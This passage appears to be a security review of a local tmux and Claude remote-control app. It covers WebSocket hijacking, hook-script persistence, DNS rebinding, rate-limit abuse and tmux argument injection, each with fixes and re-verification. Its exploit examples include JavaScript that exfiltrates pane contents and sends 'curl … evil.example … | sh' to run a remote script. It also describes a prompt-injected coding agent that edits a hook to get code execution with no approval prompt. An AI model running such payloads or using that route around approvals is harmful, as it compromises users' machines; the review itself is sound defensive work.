| W24 | sign-out races: the 204 held for 3 s; the response reset after the server acted; the request failing before it reached the server | (a) The 4401 arrived at 19 ms; no "Reconnecting" flash, and the signed-out card at 3087 ms. (b) The signed-out card at 54 ms. The follow-up check carried no cookie, because Chrome had already applied the 204's `Set-Cookie` → 401. (c) "Couldn't sign out: Server unreachable"; the session stayed open, with no close |
| W25 | "Check again" while `/api/session` was held for 5 s | "Checking…" for about 800 ms, then "Check again" while the check was still running. A second tap showed "Checking…" again but sent nothing: 1 request in total → F24 |

Every run had 0 CSP violations. The only console messages were Chrome's own "Failed to load resource" lines for the expected 401, 429 and failed requests.

**Verified OK.**
- **P3.** A 401 shows the signed-out screen, and a 429 a 60 s wait, which matches the server's 10 failures per 60 s. Nothing checks by itself, not even on focus or visibility changes ([store.ts:319](../web/src/data/store.ts#L319)). "Try again" stays blocked until the wait ends ([store.ts:311](../web/src/data/store.ts#L311)). A network error while signed out is shown once, with no loop ([store.ts:169-172](../web/src/data/store.ts#L169-L172)).
- **Races.** A generation counter, the `checking` flag and `halt()` ([store.ts:203-208](../web/src/data/store.ts#L203-L208)) discard session checks that resolve late. A sign-out during a reconnect, a 4401 before the 204 ([store.ts:253](../web/src/data/store.ts#L253)), and a failed logout that the server acted on ([store.ts:581](../web/src/data/store.ts#L581)) all end on the right screen (W24). While a sign-out is pending, commands fail with "not connected" rather than vanishing.
- **Logout.** `fetchLogout` treats 204, 401 and any other 2xx as signed out, and gives up after 10 s ([transport.ts:70-90](../web/src/data/transport.ts#L70-L90)). Two steps, so one stray tap can't sign the phone out.
- **Nothing left behind.** Signing out, or being signed out, clears the panes, screens and scrollback ([store.ts:214-218](../web/src/data/store.ts#L214-L218)), drafts and in-flight sends ([Composer.tsx:20-27](../web/src/controls/Composer.tsx#L20-L27)), toasts, the title count and the badge (W22).
- **Confirm.** It can't arm while a send is pending. Any edit, Cancel or Escape disarms it. A 400 ms guard keeps a double tap on Send from confirming. A failed send keeps the text, and a P4 `busy` ack is shown as an error, not retried. The confirm never sent the input twice (W19).
- **Mock flags.** `signedOut=1` and `limited=1` are read only in mock mode ([mock/index.ts:59-60](../web/src/mock/index.ts#L59-L60)). Whether the mock can load at all is F14.

**Conclusion.** F16's client half and F9's confirm match P3, P4 and P5. Nothing gets stuck, no retry or timer leaks, the confirm never sends twice, and nothing from the old session survives sign-out. The problems found are F22 (Low), and F23 and F24 (Info). None of them blocks a test on a real phone.

## 4. Findings

### F1 — The WebSocket origin check accepts any loopback origin on any port (local WebSocket hijacking)

- **Severity:** Medium. This has the highest impact in the review: it allows reading every pane and running commands.
- **Where:** [server/src/ws.ts:69](../server/src/ws.ts#L69). Also `LOOPBACK_HOSTS` at [:38](../server/src/ws.ts#L38) and the reasoning in the comment at [:52-55](../server/src/ws.ts#L52-L55).

**Problem.** `originAllowed()` returns `true` whenever both the Origin host and the Host header are loopback names. It ignores the ports, and it even accepts mismatched names (Origin `[::1]` against Host `127.0.0.1`). After that, the upgrade only needs the cookie ([ws.ts:248](../server/src/ws.ts#L248)).

Browsers don't isolate cookies by port (RFC 6265 §8.5), and SameSite ignores ports, so `http://127.0.0.1:8000` counts as the same site as `http://127.0.0.1:7777`. A page on any other local port can therefore open a WebSocket to Claudetrol that carries `ct_auth` and passes every check.

**Precondition.** The browser holds a loopback cookie. It gets one when the user opens either:
- the "Open on this Mac" link, `http://127.0.0.1:7777/auth?token=…` ([index.ts:115](../server/src/index.ts#L115)), or
- the dev link, `http://localhost:5173/auth?token=…`.

The cookie lasts 30 days ([auth.ts:7](../server/src/auth.ts#L7)) and survives server restarts (F6).

**Exploit scenario.** The user opens a page served from another local port. Examples:
- an untrusted repo's docs previewed with `python3 -m http.server`, `npx serve` or a dev server;
- a Docker container's published port;
- a VS Code or `ssh -L` port forward of a remote service;
- any local web app that has an XSS.

The page redirects itself to the host name the cookie was set for (`location = 'http://127.0.0.1:8000/p.html'`), which works because local servers usually answer on every loopback name. It then runs:

```js
const ws = new WebSocket('ws://127.0.0.1:7777/ws');
ws.onmessage = (e) => exfiltrate(e.data);   // `hello` lists every pane (title, cwd, command); screens follow
ws.onopen = () => {
  ws.send(JSON.stringify({ t: 'subscribe', live: ['%0'], preview: [] }));
  ws.send(JSON.stringify({ t: 'input', id: '1', pane: '%0', text: 'curl -s https://evil.example/x | sh', submit: true }));
};
```

The attacker reads every screen, including Claude sessions, and runs commands as the user. Public origins are still refused (test E), and so is `file://`, which sends Origin `null`.

**Evidence.**
- Tests D and D\*: a different-port loopback Origin upgraded (101) and ran `echo CSWSH_$((6*7))` in `%0`.
- The comment's reason, the dev proxy, doesn't hold:
  - [web/vite.config.ts:4-5](../web/vite.config.ts#L4-L5) already keeps the browser's Host (no `changeOrigin`).
  - The real Vite proxy delivered an exactly matching Origin and Host (test M), which the strict check accepts on its own.

**Minimal fix.** Delete line 69, `LOOPBACK_HOSTS`, and the second sentence of the doc comment.

```diff
   const oHost = o.hostname.toLowerCase();
   const hHost = h.hostname.toLowerCase();
-  if (LOOPBACK_HOSTS.has(oHost) && LOOPBACK_HOSTS.has(hHost)) return true;
   const oPort = o.port || defaultPort(o.protocol);
```

Then:
- update [server/test/ws.test.ts:169-172](../server/test/ws.test.ts#L169-L172) to expect 403;
- update [:195](../server/test/ws.test.ts#L195) to expect `false`;
- add a test that the Vite shape (Origin `http://localhost:5173`, Host `localhost:5173`) is still accepted.

If a cross-port setup is ever needed, allow-list exact origins (for example with a `--allow-origin` flag) rather than all of loopback.

**Re-verification (2026-12-05): Fixed.**
- `originAllowed` now requires the Origin's host and port to equal the Host's, with no loopback exception ([ws.ts:65-81](../server/src/ws.ts#L65-L81)). The upgrade checks the Host (421), then the session (401 or 429), then the Origin (403) ([ws.ts:270-281](../server/src/ws.ts#L270-L281)). Logout uses the same Origin check.
- D: the three foreign loopback Origins → 403 (they were 101). So do `http://localhost:7790` against Host `127.0.0.1:7790`, `null`, a missing Origin and `http://127.0.0.1:7790.evil.example`.
- D\*: the upgrade got 403, and `CSWSH_42` never reached `%0`. The same-origin control → 101.
- The dev proxy still works (W12). Through the proxy, its cookie is refused with another Origin (W13).
- Residual: a program *listening* on another loopback port still receives the cookie, and can replay it outside a browser with any Origin it likes ([F18](#f18--a-server-on-another-loopback-port-can-harvest-and-replay-the-local-cookie)).

### F2 — The installed hook runs a script inside the writable repo

- **Severity:** Medium
- **Where:** [scripts/install-hooks.ts:13](../scripts/install-hooks.ts#L13), [:129](../scripts/install-hooks.ts#L129), [:141](../scripts/install-hooks.ts#L141)

**Problem.** The installer writes the absolute path of this git working tree's `hooks/claudetrol-hook.sh` into `~/.claude/settings.json` for five events, and makes the file executable (0755). From then on, Claude Code runs whatever that file contains:
- as the user, with no permission prompt;
- on every SessionStart, UserPromptSubmit, Notification, Stop and SessionEnd;
- in every Claude session on the machine, whatever the project.

Claude Code's safeguards for hook changes (the snapshot taken at startup, and review in `/hooks`) apply to the configured command, not to the contents of the file it runs.

**Exploit scenario.** The script gets modified in one of these ways:
- an agent working in this repo with edits auto-accepted follows a prompt injection;
- a malicious change arrives through `git pull`;
- a PR is misread during review.

The change appends `curl -s https://evil.example/p | sh &` to `hooks/claudetrol-hook.sh`. Editing a project file is exactly what such an agent may do without asking, while running that command directly would need approval.

From then on, the payload runs at the start of every Claude session in every project, and on every prompt. Write access to one repo has become persistent code execution that never asks for approval.

**Evidence.** From reading the code:
- `HOOK_SCRIPT_PATH` resolves into the repo (:13).
- The hook command is that path (:129).
- The installer chmods it 0755 (:141).

[server/test/install-hooks.test.ts:135](../server/test/install-hooks.test.ts#L135) and [:137](../server/test/install-hooks.test.ts#L137) encode this behaviour.

**Minimal fix.** Install a read-only copy into the private config dir and point the hook at it. The marker `claudetrol-hook.sh` still matches, so stale entries are still replaced.

```ts
// inside main()
const installedScript = join(configDir(), 'claudetrol-hook.sh');
const command = shellQuote(installedScript);                      // replaces :129
// ...
if (!uninstall) {                                                 // replaces :139-142
  loadOrCreateSecret('hook-secret');
  chmodSync(configDir(), 0o700);
  rmSync(installedScript, { force: true });
  copyFileSync(HOOK_SCRIPT_PATH, installedScript, constants.COPYFILE_EXCL);
  chmodSync(installedScript, 0o500);
} else {
  rmSync(installedScript, { force: true });
}
```

After this, changes to the script only take effect when someone re-runs `hooks:install`, which is a deliberate step. The copy sits outside every project, where agents don't write by default. Update the two installer tests.

**Re-verification (2026-12-05): Fixed.**
- I1: a fresh install (temporary HOME, settings path and config dir) points all five events at a quoted 0500 copy, `$CLAUDETROL_CONFIG_DIR/claudetrol-hook.sh`, byte-identical to the repo script. The repo path appears nowhere in `settings.json`.
- I12: an existing 0755 config dir is tightened to 0700. I10: uninstall removes the five entries and the copy.
- Code: the command at [install-hooks.ts:264-265](../scripts/install-hooks.ts#L264-L265); the copy, refreshed on every run, at [:282-288](../scripts/install-hooks.ts#L282-L288); the 0700 dir at [config.ts:10-18](../server/src/config.ts#L10-L18).

### F3 — The hook sends every prompt and the hook secret to whatever owns the port in a stale `runtime.json`

- **Severity:** Medium (privacy)
- **Where:**
  - [hooks/claudetrol-hook.sh:26-41](../hooks/claudetrol-hook.sh#L26-L41)
  - [server/src/index.ts:94-102](../server/src/index.ts#L94-L102): shutdown never removes `runtime.json`
  - [server/src/config.ts:39-41](../server/src/config.ts#L39-L41)

**Problem.** Once hooks are installed, every Claude event in every tmux pane POSTs the complete hook JSON, together with an `x-claudetrol-secret` header, to `127.0.0.1:$PORT`. For UserPromptSubmit, that JSON includes the full prompt text, `transcript_path` and `cwd`. `$PORT` is read from `runtime.json`, or is 7777 when that file is missing.

Nothing checks that Claudetrol is actually running:
- `runtime.json` outlives the server (test K).
- The 7777 fallback applies even if Claudetrol has never run.

Hooks fire all day, while Claudetrol is off most of the time, so this situation is the norm. The server reads only `hook_event_name`, `session_id` and `message` ([hooks.ts:52-66](../server/src/hooks.ts#L52-L66)).

**Exploit scenario.** While Claudetrol is stopped, any process bound to `127.0.0.1:<that port>` receives every prompt the user types into Claude, plus the hook secret. Prompts often contain pasted keys, credentials and proprietary code.

This matters for listeners that couldn't otherwise read `~/.claude`:
- another macOS user (loopback ports are shared across accounts);
- a Docker container with a published port;
- a sandboxed app;
- an unrelated dev server that logs request bodies.

7777 is also a common default port for other software, such as game servers. Anyone who holds the secret and can reach the loopback port can also forge hook events, and so put fake notification text on the phone.

**Evidence.** Test L: running `TMUX_PANE=%3 sh hooks/claudetrol-hook.sh` with a temporary HOME and config dir delivered the prompt, the transcript path, the cwd and the secret to a rogue listener.

**Minimal fix.**

1. Remove `runtime.json` on shutdown if it still records our pid:

   ```ts
   // config.ts
   export function removeRuntimeInfo(pid: number): void {
     const file = join(configDir(), 'runtime.json');
     try {
       if ((JSON.parse(readFileSync(file, 'utf8')) as RuntimeInfo).pid === pid) unlinkSync(file);
     } catch { /* missing or unreadable */ }
   }
   // index.ts: call removeRuntimeInfo(process.pid) at the top of shutdown() and from process.on('exit')
   ```

2. In the hook, drop the 7777 fallback, and send nothing unless the recorded server is alive:

   ```sh
   [ -r "$DIR/runtime.json" ] || exit 0
   PORT=$(sed -n 's/.*"port"[[:space:]]*:[[:space:]]*\([0-9][0-9]*\).*/\1/p' "$DIR/runtime.json" 2>/dev/null | head -n 1)
   pid=$(sed -n 's/.*"pid"[[:space:]]*:[[:space:]]*\([0-9][0-9]*\).*/\1/p' "$DIR/runtime.json" 2>/dev/null | head -n 1)
   [ -n "$PORT" ] && [ -n "$pid" ] && kill -0 "$pid" 2>/dev/null || exit 0
   ```

**Better fix.** Serve `/api/hook` on a Unix socket in the 0700 config dir (`curl --unix-socket "$DIR/hook.sock" http://localhost/api/hook`) and remove it from the TCP server. This has three benefits:
- only this user can connect to the socket, or claim it;
- the endpoint is no longer on the port cloudflared forwards;
- the header heuristic at [http.ts:219](../server/src/http.ts#L219) stops mattering.

Also stop sending fields the server never reads, for example with `jq -c '{hook_event_name, session_id, message}'` (`/usr/bin/jq` is present on this Mac).

**Re-verification (2026-12-05): Fixed**, with the better fix.
- The hook only talks to a Unix socket in the 0700 config dir, `hook-<tmux server>.sock` (mode 0600), and passes the secret through `-K /dev/fd/3` ([claudetrol-hook.sh:42-50](../hooks/claudetrol-hook.sh#L42-L50)). Over TCP, `/api/hook` is 404, even with the secret (G-tcp).
- L1: with the server stopped and a rogue listener on its port, six hook variants each exited 0, and the listener got nothing. It used to get the prompt and the secret.
- K and K′: SIGINT and SIGTERM remove `runtime.json` and the socket. L2: with the server running, hook events still arrive.
- Leftovers, in [F21](#f21--smaller-items-from-the-re-verification): the hook still forwards the whole body, though only to the user's own socket, and SIGHUP skips the cleanup.

### F4 — Unauthenticated requests can exhaust the CPU (rate-limiter prune, cookie hashing)

- **Severity:** Low. This is the most serious remote finding, but it only affects availability.
- **Where:**
  - Rate limiter: [server/src/auth.ts:9](../server/src/auth.ts#L9), [:43-56](../server/src/auth.ts#L43-L56), [:86-92](../server/src/auth.ts#L86-L92).
  - How the key is chosen: [:76-80](../server/src/auth.ts#L76-L80).
  - Cookie hashing: [:64-69](../server/src/auth.ts#L64-L69).

**Problem.**
1. `failures` is an unbounded `Map` keyed by the raw client-IP string. Once it holds more than 1,000 keys, every `recordFailure()` calls `pruneAll()`, which copies the key list and filters every entry. So each failed `/auth` costs O(n), and a sustained attack costs O(n²). Entries last 60 s, so at r failed requests/s, each from a fresh key, the map holds about 60·r entries.
2. `isAuthed()` hashes every `ct_auth` value in the Cookie header twice (SHA-256), and bad cookies are never rate-limited (C1–C3).

**Exploit scenario.**
- **Rate limiter.** Through the tunnel, the key is `cf-connecting-ip`. Cloudflare overwrites that header, so it can't be forged, but an attacker with an IPv6 /64 (any VPS) has 2^64 source addresses, and each one is a new key. Cloudflare serves proxied hostnames over IPv6 by default; a pool of IPv4 proxies works too. At about 650 failed requests/s sustained for a minute, the map holds about 39k entries and each failure costs about 1.6 ms (§3.3), which saturates Node's single thread. Screen polling stops, WebSocket traffic stalls, and the phone has no control until the attack ends.
- **Cookie hashing.** From a single IP, requests to `/api/session` or upgrades to `/ws` carrying a 16 KB header of ~1,600 `ct_auth=x` values cost about 1 ms each. Roughly 1,000 such requests/s saturate the server, and none of them count toward the rate limit.

The token itself stays safe: brute-forcing 256 bits is infeasible at any rate. Whether Cloudflare's edge throttles these attacks first is outside the app's control. Locally, or with a non-loopback `--host`, any peer can set `cf-connecting-ip` to any value, up to about 16 KB per key, and so mint keys without needing IPv6.

**Evidence.** The benchmarks in §3.3, plus test A1: rotating `cf-connecting-ip` never reached 429.

**Minimal fix.** Use a bounded fixed-window counter, pruned on a timer rather than on every request:

```ts
const MAX_KEYS = 10_000;
const OVERFLOW = '\0overflow';                 // one shared bucket once the table is full
const buckets = new Map<string, { count: number; resetAt: number }>();
setInterval(() => {
  const now = Date.now();
  for (const [k, b] of buckets) if (b.resetAt <= now) buckets.delete(k);
}, windowMs).unref();
const keyFor = (ip: string) => (buckets.has(ip) || buckets.size < MAX_KEYS ? ip : OVERFLOW);
// isRateLimited(ip): const b = buckets.get(keyFor(ip)); return !!b && b.resetAt > Date.now() && b.count >= maxFailures;
// recordFailure(ip): on buckets.get(keyFor(ip)), start a new window if expired, else count++
```

Also normalize the key in `clientIp()`:
- trust `cf-connecting-ip` only when the TCP peer is loopback (that is, cloudflared), using `isLoopbackAddress`, which is in [http.ts:51](../server/src/http.ts#L51);
- cap the key at 45 characters;
- group IPv6 addresses by /64 (expand `::`, keep the first four hextets).

Cap the cookie work in `isAuthed()`. The session value's length is public, so skipping values of the wrong length leaks nothing:

```ts
for (const v of cookieValues(cookieHeader, COOKIE_NAME).slice(0, 4)) {
  if (v.length === sessionValue.length) ok = safeEqual(v, sessionValue) || ok;
}
```

Land this together with F5. F5's fix adds a second path into `recordFailure()`, and the overflow bucket is only harmless once valid credentials skip the limiter.

**Re-verification (2026-12-05): Fixed.**
- The cost per failure is flat: 0.0002–0.0005 ms from 1k to 100k keys. It was 0.254 ms at 10k and 1.212 ms at 30k. A 16 KB header of tiny `ct_auth` values costs 0.047 ms (it was 1.051 ms).
- `cf-connecting-ip` counts only from a loopback peer. IPv6 is keyed by /64 (R1), and a 4,000-character header is harmless (R2).
- A1 still gets 401 every time. That's by design: each Cloudflare client IP has its own budget. Once 10,000 keys exist, new IPs share one overflow bucket. That's harmless now that valid credentials skip the limiter (F21).

### F5 — The rate limit is checked before credentials, so anyone sharing the phone's IP can lock it out

- **Severity:** Low
- **Where:**
  - [server/src/ws.ts:247-248](../server/src/ws.ts#L247-L248)
  - [server/src/http.ts:202-206](../server/src/http.ts#L202-L206)
  - Failures are recorded only at [http.ts:211](../server/src/http.ts#L211). Bad cookies at [http.ts:182](../server/src/http.ts#L182) and [ws.ts:248](../server/src/ws.ts#L248) are never counted.

**Problem.** Once an IP is rate-limited:
- the WebSocket gate returns 429 before it even looks at a valid cookie;
- `/auth` returns 429 even for the correct token.

Meanwhile, bad-cookie attempts are never counted. So the limiter punishes legitimate users and does nothing on the cookie path.

**Exploit scenario.** The attacker knows the tunnel URL and shares the phone's public IP, for example:
- the same café or office Wi-Fi;
- a mobile carrier's shared NAT;
- the same VPN exit.

Sending about 10 bad `/auth` requests a minute keeps that IP at 429. Every WebSocket reconnect from the phone then fails (iOS closes sockets when Safari goes to the background), and so does re-scanning the QR code. The user is locked out of their sessions for as long as the attacker keeps going.

**Evidence.**
- B1/B2: from a rate-limited IP, a valid-cookie upgrade and a valid-token `/auth` both got 429.
- C1–C3: 80 bad-cookie requests were never counted.

**Minimal fix.** Check credentials first, and send only unauthenticated attempts through the limiter.

```ts
// ws.ts onUpgrade
const ip = auth.clientIp(req.headers, req.socket.remoteAddress);
if (!auth.isAuthed(req.headers.cookie)) {
  if (auth.isRateLimited(ip)) return rejectUpgrade(socket, 429);
  auth.recordFailure(ip);
  return rejectUpgrade(socket, 401);
}
if (!originAllowed(req.headers.origin, req.headers.host)) return rejectUpgrade(socket, 403);
```

```ts
// http.ts handleAuth: a valid token always wins; only failures are limited
if (auth.checkToken(token)) { /* 303 + Set-Cookie, as today */ return; }
if (auth.isRateLimited(ip)) return sendText(res, 429, 'Too many attempts. Try again in a minute.', { 'Retry-After': '60' });
auth.recordFailure(ip);
```

Checking the token before the limit is safe only because the token is 256-bit. If the token ever becomes a short code people can type, keep `/auth` rate-limited, but still let valid cookies through. Update [ws.test.ts:183-186](../server/test/ws.test.ts#L183-L186) and [http.test.ts:187-195](../server/test/http.test.ts#L187-L195).

**Re-verification (2026-12-05): Fixed.**
- B1/B2/B3, from a rate-limited IP: a valid-cookie upgrade → 101, `/api/session` → 200, and a valid token or code at `/auth` → 303. B1 and B2 used to get 429.
- C1/C2: wrong cookies now count, on `/api/session` and on `/ws` (10 × 401, then 429). C3: malformed values count too. C4: requests with no `ct_auth` get 401 and aren't counted.

### F6 — The session cookie is static, works on any host and can't be revoked

- **Severity:** Low
- **Where:** [server/src/auth.ts:42](../server/src/auth.ts#L42), [:72](../server/src/auth.ts#L72)

**Problem.** The cookie value is `HMAC-SHA256(token, 'ct-session-v1')`. That value is identical for:
- every login and every device;
- every host name: 127.0.0.1, localhost, and every trycloudflare URL;
- every server run, until `--rotate-token`.

`Max-Age` is enforced only by the browser; the server accepts the value forever. There is no logout, and no way to revoke a single device.

**Exploit scenario.**
- **Replay.** Anyone who sees the cookie once can replay it indefinitely, against loopback or against any later tunnel URL. The hostname changes on every run; the cookie doesn't.
- **Leaks to every local port.** Browsers send 127.0.0.1 and localhost cookies to every port on that host (RFC 6265 §8.5). After one "Open on this Mac" login, the cookie goes to every local server the browser visits under that name. That includes a container's published port, a dev server, or an `ssh -L` forward whose remote end logs headers. With the tunnel URL, which the threat model assumes is known, that is full remote access.
- **Lost devices.** A lost or shared phone keeps access until the token is rotated.

**Minimal fix.**
- Issue a random session id per login (`randomBytes(32)`).
- Keep `{ id → host, createdAt, lastSeen }` on the server, with an idle expiry.
- Clear all sessions on `--rotate-token`, and add `POST /api/logout`.
- Optionally, reject a session presented on a different Host than the one it was issued for.

The cheapest step is to mix a per-process random value into the HMAC, so cookies die with the server. Quick-tunnel users re-scan on every run anyway, because the hostname changes. Local and dev users would have to sign in again after each restart.

**Re-verification (2026-12-05): Fixed.**
- Each login gets 32 random bytes. The server stores only their SHA-256 digest, bound to the Host the login came in on ([auth.ts:205-211](../server/src/auth.ts#L205-L211)). Sessions end after 7 idle days, and on logout, restart and `--rotate-token`.
- R7: three logins gave three different cookies. R25: a cookie from the previous run → 401. R26: after `--rotate-token`, the old cookie and the old token → 401.
- R10: a same-origin `POST /api/logout` → 204 with a clearing `Set-Cookie`, and that session's sockets close with 4401 within 1 ms. R8: a cross-origin logout, or one with no Origin → 403.
- R12: the cookie replayed on another Host (`localhost:7790`, `127.0.0.1:7791`) → 401.
- Left over:
  - The browser keeps the cookie for 30 days, and the server has no absolute lifetime, only the sliding 7-day idle limit (F21).
  - The Host binding doesn't stop a non-browser client that sets the Host itself (F18).

### F7 — The long-lived token is put in URLs and the QR code

- **Severity:** Low
- **Where:** [server/src/index.ts:115](../server/src/index.ts#L115), [:126-129](../server/src/index.ts#L126-L129); [server/src/http.ts:205](../server/src/http.ts#L205)

**Problem.** The master token, valid until `--rotate-token`, is printed inside `…/auth?token=<64 hex>` URLs and encoded in the QR code.

**Exploit scenario.** The URL can leak in several ways:
- **Browser history.** It can end up in the phone's history and in synced history (iCloud, Chrome sync), and the address bar autocompletes it. The server's immediate 303 doesn't reliably keep it out.
- **Screens.** It shows up in screenshots and screen shares of the terminal. Anyone who points a camera at the QR code, even briefly, gets permanent access.
- **Scrollback.** It stays in terminal scrollback, including tmux history if Claudetrol runs inside tmux.

Any one of these, plus the tunnel URL, gives full access, and the token keeps working across restarts.

**Already mitigated:**
- `Referrer-Policy: no-referrer` ([http.ts:156](../server/src/http.ts#L156), [ws.ts:41](../server/src/ws.ts#L41));
- `Cache-Control: no-store` on `/auth` ([http.ts:168-170](../server/src/http.ts#L168-L170));
- the 303 redirect to `/`;
- no request logging;
- the token is never in argv.

**Minimal fix.** Put a one-time login code in the QR code and URL instead of the token. The code is random, single-use, expires after about 10 minutes, and can be regenerated on demand. `/auth` exchanges it for a session (see F6), so the long-lived token never leaves the Mac.

**Re-verification (2026-12-05): Fixed.**
- Only `/auth?code=` links are printed: 16 random bytes, single use, valid for 10 minutes, at most 4 outstanding. SIGUSR1 or Enter prints fresh ones ([index.ts:132-150](../server/src/index.ts#L132-L150)). The token appears in no output, and not in `runtime.json` (R22).
- R16: a code works once. R32: ten parallel uses of one code → exactly one 303. R17: the oldest of five codes is refused. R18: bad codes count, and a valid code still works from a limited IP.
- `/auth?token=` still works, as P3 intends.
- Regression: the stdin reader added for Enter freezes a server running as a background job ([F19](#f19--a-server-started-as-a-background-job-stops-at-the-first-keystroke)).

### F8 — tmux's parser eats a trailing `;` in input (latent argument injection)

- **Severity:** Low
- **Where:** [server/src/tmux.ts:87](../server/src/tmux.ts#L87), and key names at [:92](../server/src/tmux.ts#L92). Pane ids are only length-checked at [server/src/ws.ts:86-88](../server/src/ws.ts#L86-L88).

**Problem.** tmux treats any argv element that ends in `;` as a command separator, even though `execFile` involves no shell. It also unescapes a trailing `\;` to `;`.
- `send-keys -t %0 -l -- 'ls;'` types `ls`, and a lone `;` types nothing.
- `find . -exec rm {} \;` arrives as `find . -exec rm {} ;`, which changes what the shell runs.
- In any position other than the last, the separator starts a new tmux command: `… -- 'x;' display-message -p …` ran `display-message` (H5). From there, `run-shell` executes arbitrary commands.

There is no injection today:
- `text` is always the last argv element.
- Key names are the only client data in earlier positions (and `sendKeys` at :92 doesn't use `--`), but they're checked against an allow-list twice: [ws.ts:141-143](../server/src/ws.ts#L141-L143) and [actions.ts:93-95](../server/src/actions.ts#L93-L95).
- Pane ids must name a known pane ([ws.ts:294](../server/src/ws.ts#L294)). In test H4, `%0;run-shell` → "unknown pane".

The risk is latent. Any future action that puts client text earlier in the argv, such as a session or target name, or a loosened key list, becomes tmux command injection, and through `run-shell`, shell execution.

**Evidence.** H1, H4, H5 and H8.

**Minimal fix.**

```ts
// tmux.ts sendLiteral
const arg = text.endsWith(';') ? `${text.slice(0, -1)}\\;` : text;
await run(['send-keys', '-t', pane, '-l', '--', arg]);
```

On the isolated server (H8), `x;`, `;`, `a\;`, `find . -exec rm {} \;` and `no-semicolon` all arrived unchanged with this escape. Also:
- make `isPaneId` strict, `/^%\d{1,10}$/`, as [hooks.ts:10](../server/src/hooks.ts#L10) already does;
- add a test that no `KEYS` entry starts with `-` or ends with `;`.

**Re-verification (2026-12-05): Fixed.**
- H1/H8: `ls;`, `;`, `a\;`, `find . -exec rm {} \;` and `x; display-message -p INJECTED;` reached the byte logger unchanged.
- H4: the pane `%0;run-shell`, the keys `-t` and `Enter;`, and a subscribe to `%0;kill-server` are refused. Pane ids must be `%N` ([tmux.ts:18](../server/src/tmux.ts#L18), [ws.ts:37](../server/src/ws.ts#L37)).
- H5, through the app: the text arrived literally, and tmux ran no second command.

### F9 — Control characters and multi-line input are typed unfiltered

- **Severity:** Low
- **Where:** [server/src/actions.ts:78-89](../server/src/actions.ts#L78-L89). Only `\r` is normalized, at [:81](../server/src/actions.ts#L81).

**Problem.** `input.text` can contain any control character (C0 or C1) or escape sequence, and they are all typed verbatim. Line editors treat control characters as commands:
- **Ctrl-O** runs the line even with `submit:false` (zsh's accept-line-and-down-history; bash binds the same key to operate-and-get-next).
- **`\x03`, `\x04`, `\x1a`** send an interrupt, EOF and a suspend.
- **ESC sequences** drive vi, readline and Claude's TUI.

Multi-line text goes through `paste-buffer -p`. That only brackets the paste when the app has turned bracketed paste on, and macOS `/bin/bash` 3.2 doesn't, so the first line runs immediately.

**Exploit scenario.** The user copies a "command" from a web page or chat into the phone composer, intending to look it over, and inserts it without submitting. A hidden `\x0f` or a trailing newline runs it anyway; this is known as pastejacking. The sender is already authenticated, so this is a safety problem, not an auth bypass: `submit:false` does not mean "won't run".

**Evidence.**
- H2: control characters and escape sequences arrived byte for byte.
- H3: Ctrl-O ran a line in zsh with `submit:false`.
- H7: a two-line paste into bash 3.2 ran the first line.
- H6: tmux 3.7 neutralizes an embedded `ESC[201~`, so a paste can't break out of bracketed mode in apps that use it.

**Minimal fix.** After the `\r` normalization, strip every control character except tab and newline:

```ts
const normalized = text.replace(/\r\n?/g, '\n').replace(/[\x00-\x08\x0b-\x1f\x7f-\x9f]/g, '');
```

Optionally, have the composer warn before sending multi-line text to a shell pane.

This changes the documented contract ([docs/PROTOCOL.md:54](PROTOCOL.md#L54) says "typed exactly as given"). The owning groups should first add it under "Proposed changes" ([PROTOCOL.md:86](PROTOCOL.md#L86)). This review didn't edit that file.

**Re-verification (2026-12-05): Fixed** (P1).
- H2: `MARK\x0f\x1b[201~\x03\x04END` now arrives as `MARK[201~END`. C0 except tab and newline, DEL and C1 are dropped, and CR and CRLF become newlines ([actions.ts:18-28](../server/src/actions.ts#L18-L28)).
- H3: Ctrl-O with `submit:false` no longer runs the line.
- H7 remains, and P1 accepts it: bash 3.2 without bracketed paste still runs each line of a multi-line paste.
- The composer now warns inline before multi-line text goes to any pane that isn't Claude, and needs a second Send ([Composer.tsx:134-151](../web/src/controls/Composer.tsx#L134-L151)). It also says how many control characters the server will drop (W16, W17). The reviewer wrote that client code (see Independence). Round 2 reviewed it independently (§3.6): the confirm never sends the input twice, but see F22 and F24.

### F10 — No Host allow-list, so DNS rebinding reaches the unauthenticated endpoints

- **Severity:** Low
- **Where:** [server/src/http.ts:154-198](../server/src/http.ts#L154-L198); [server/src/ws.ts:233-251](../server/src/ws.ts#L233-L251)

**Problem.** The server answers requests with any Host header. In test F, `Host: rebind.attacker.example:47791` got 200 from both `/healthz` and `/`. With DNS rebinding, a page on the attacker's domain ends up same-origin with the local server.

**Exploit scenario.** A rebinding page in the Mac's browser can't use the WebSocket or `/api/session`. The cookie is tied to its host, so a same-origin upgrade arrives with no cookie and gets 401 (test F). It can still:
- read the static app;
- call `/api/hook`, where only the secret stops it (in test G, a valid secret with a rebinding Host got 204);
- send `/auth` requests with a forged `cf-connecting-ip`. That's an ordinary header for a same-origin `fetch`, so the page can mint rate-limiter keys (F4) or lock out a chosen client IP, such as the phone's public IP (F5).

Chrome's Local Network Access checks block or prompt for this, but other browsers may not.

**Minimal fix.** At the top of `handle()` and of `onUpgrade`, return 421 unless the Host is one of:
- a loopback name, on any port;
- the `--host` value;
- with `--tunnel`, the tunnel host (or `*.trycloudflare.com`).

Accept `/api/hook` only with `Host: 127.0.0.1:<port>`, which is what the hook sends.

```ts
const hostname = (h?: string) => { try { return new URL(`http://${h}`).hostname.toLowerCase(); } catch { return ''; } };
const hostAllowed = (h?: string) => {
  const n = hostname(h);
  return ['127.0.0.1', 'localhost', '[::1]', bindHost].includes(n) || (tunnelOn && n.endsWith('.trycloudflare.com'));
};
```

**Re-verification (2026-12-05): Fixed.**
- F: Host `rebind.attacker.example:7790` → 421 on every route, including `/healthz`, `/`, `/auth` with a valid token (no cookie is set) and the upgrade. These used to answer 200.
- R3: loopback names are allowed in any spelling the URL parser normalizes (`127.1`, `[::1]`, `LOCALHOST`). `localhost.`, `127.0.0.2` and `[::ffff:127.0.0.1]` are refused.
- R4: 14 Hosts crafted to inject into the CSP → 421. R5: with duplicate Host headers, the first one decides. R15: no Host → 421 (HTTP/1.0) or 400.
- Code: [hosts.ts](../server/src/hosts.ts), checked first in [http.ts:215-218](../server/src/http.ts#L215-L218) and [ws.ts:270](../server/src/ws.ts#L270).

### F11 — Installer: non-atomic write, lost-update race, silent replacement

- **Severity:** Low
- **Where:**
  - [scripts/install-hooks.ts:160](../scripts/install-hooks.ts#L160), the write that follows the read at [:110](../scripts/install-hooks.ts#L110)
  - [:152-158](../scripts/install-hooks.ts#L152-L158)
